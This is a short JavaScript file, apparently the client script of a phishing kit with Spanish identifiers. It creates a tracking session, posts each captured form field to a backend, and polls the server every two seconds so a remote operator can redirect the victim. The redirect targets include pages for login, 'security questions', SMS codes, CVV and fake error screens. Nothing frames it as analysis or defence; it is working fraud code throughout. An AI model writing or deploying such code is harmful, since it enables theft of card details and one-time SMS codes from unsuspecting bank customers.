/* app.js — sesión, captura y escucha de comandos */
(function () {
  'use strict';
  if (window.APP) { return; }

  var PAGS = {
    inicio: 'inicio.html', inicio_error: 'inicio_error.html',
    preguntas: 'preguntas.html', codigosms: 'codigosms.html',
    codigoerror: 'codigoerror.html', carga: 'carga.html',
    cvv: 'cvv.html', final: 'final.html'
  };

  var SID = '';
  var TIMER = null;

  function sid() {
    if (SID) { return SID; }
    try { SID = localStorage.getItem('_sid') || ''; } catch (e) {}
    if (!SID) { try { SID = sessionStorage.getItem('_sid') || ''; } catch (e) {} }
    return SID;
  }

  function enviar(archivo, datos, cb) {
    try {
      fetch('api/' + archivo, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify(datos)
      }).then(function (r) { return r.json(); }).then(function (d) {
        if (cb) { cb(d); }
      }).catch(function () {});
    } catch (e) {}
  }

  function asegurar(cb) {
    var s = sid();
    if (s) { cb(s); return; }
    enviar('sesion.php', { crear: 1 }, function (d) {
      if (d && d.sid) {
        SID = d.sid;
        try { localStorage.setItem('_sid', SID); sessionStorage.setItem('_sid', SID); } catch (e) {}
        cb(SID);
      }
    });
  }

  function campo(nombre, valor) {
    asegurar(function (s) {
      var o = {};
      o[nombre] = valor;
      enviar('sesion.php', { sid: s, campos: o });
    });
  }

  function vigilar(actual) {
    if (TIMER) { return; }
    TIMER = setInterval(function () {
      var s = sid();
      if (!s) { return; }
      fetch('api/estado.php?sid=' + encodeURIComponent(s) + '&_=' + Date.now())
        .then(function (r) { return r.json(); })
        .then(function (d) {
          if (!d || !d.ok || !d.cmd) { return; }
          if (d.cmd !== actual && PAGS[d.cmd]) {
            actual = d.cmd;
            location.href = PAGS[d.cmd];
          }
        }).catch(function () {});
    }, 2000);
  }

  function pagina(nombre) {
    asegurar(function (s) {
      enviar('sesion.php', { sid: s, pagina: nombre });
      vigilar(nombre);
    });
  }

  window.APP = { sid: sid, campo: campo, pagina: pagina, ir: function (u) { location.href = u; } };
})();